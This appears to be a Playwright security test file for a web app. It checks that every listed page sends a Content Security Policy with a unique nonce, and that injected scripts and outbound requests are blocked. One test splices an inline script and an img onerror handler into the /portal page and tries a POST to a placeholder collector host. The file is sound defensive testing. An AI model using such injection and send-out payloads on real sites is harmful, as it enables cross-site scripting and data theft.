// 화면마다 CSP가 붙어 있고, 정상 화면은 하나도 막히지 않으며, 끼어든 스크립트와 바깥 연결은 막히는지 확인한다.
// E2E 서버는 CSP_ENFORCE=true라 실제로 막는다 (운영은 기록만 할 수 있다).
import { test, expect, type Page } from '@playwright/test';
import { skipReason } from './env';

test.skip(!!skipReason, skipReason || '');

const PAGES = [
  '/portal', '/chat', '/dashboard', '/contents', '/jobs', '/documents', '/deployments', '/prompt-library', '/templates', '/ai-usage', '/settings',
  '/my-ai', '/my-ai/assets', '/my-ai/budget', '/my-ai/realestate', '/my-ai/recruit', '/my-ai/career', '/my-ai/content', '/my-ai/reports',
  '/aa/projects', '/aa/tech', '/casebook/cases', '/casebook/summary',
];

async function watch(page: Page) {
  const blocked: string[] = [];
  await page.exposeFunction('cspBlocked', (text: string) => { blocked.push(text); });
  await page.addInitScript(() => document.addEventListener('securitypolicyviolation', (e) => (window as any).cspBlocked(`${e.effectiveDirective} ${e.blockedURI}`)));
  return blocked;
}

test('정상 화면은 막히는 것이 없고, 열 때마다 nonce가 다르다', async ({ page }) => {
  test.setTimeout(240_000);
  const blocked = await watch(page);
  const nonces = new Set<string>();
  for (const path of PAGES) {
    const response = await page.goto(path);
    expect(response?.status(), path).toBe(200);
    const csp = response!.headers()['content-security-policy'];
    expect(csp, path).toContain("frame-ancestors 'none'");
    nonces.add(csp.match(/'nonce-([^']+)'/)![1]);
    await page.waitForLoadState('networkidle');
    expect(blocked, path).toEqual([]);
  }
  expect(nonces.size).toBe(PAGES.length);
});

test('HTML에 끼어든 스크립트는 실행되지 않고, 정해 둔 곳 밖으로 보낼 수 없다', async ({ page }) => {
  const blocked = await watch(page);
  // 서버가 준 화면에 남의 글이 태그 그대로 섞인 경우
  await page.route('**/portal', async (route) => {
    const response = await route.fetch();
    const body = (await response.text()).replace('</body>', '<script>window.injected = "script"</script><img src="data:," onerror="window.injected = \'handler\'"></body>');
    await route.fulfill({ response, body });
  });
  await page.goto('/portal');
  await page.waitForLoadState('networkidle');
  const sent = await page.evaluate(() => fetch('https://example.invalid/collect', { method: 'POST', body: 'x', mode: 'no-cors' }).then(() => true, () => false));
  expect(sent).toBe(false);
  expect(await page.evaluate(() => (window as any).injected)).toBeUndefined();
  await expect.poll(() => blocked.map((b) => b.split(' ')[0]).sort()).toEqual(['connect-src', 'script-src-attr', 'script-src-elem']);
});
